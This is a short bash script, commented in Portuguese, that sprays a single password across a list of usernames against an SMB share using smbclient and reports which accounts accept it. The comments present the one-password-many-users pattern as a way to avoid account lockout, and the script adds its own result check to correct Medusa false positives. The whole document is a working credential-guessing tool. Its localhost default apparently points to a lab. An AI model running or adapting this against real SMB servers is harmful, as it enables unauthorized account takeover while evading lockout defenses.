#!/usr/bin/env bash
# Password spraying SMB com verificacao real de autenticacao via smbclient.
# Usado como "ground truth" porque o modulo smbnt do Medusa 2.2 e legado (SMBv1)
# e gera falsos positivos contra Samba 4.x moderno.
#
# Uso: ./smb_spray_verificado.sh <host> <porta> <lista_usuarios> <senha>
# Ex.: ./smb_spray_verificado.sh 127.0.0.1 4445 wordlists/usuarios_smb.txt 'Verao@2024'
set -u
HOST="${1:-127.0.0.1}"
PORT="${2:-4445}"
USERS="${3:-wordlists/usuarios_smb.txt}"
PASS="${4:-Verao@2024}"
SHARE="compartilhado"

echo "[*] Password spraying em //$HOST:$PORT  (senha unica: $PASS)"
echo "[*] Objetivo: 1 senha x N usuarios -> evita bloqueio por tentativas"
echo "--------------------------------------------------------------"
while IFS= read -r u; do
  [ -z "$u" ] && continue
  if smbclient -p "$PORT" "//$HOST/$SHARE" -U "$u%$PASS" -c 'quit' >/dev/null 2>&1; then
    echo "[+] VALIDO:   $u : $PASS"
  else
    echo "[-] invalido: $u"
  fi
done < "$USERS"
echo "--------------------------------------------------------------"
echo "[*] Fim do spraying."
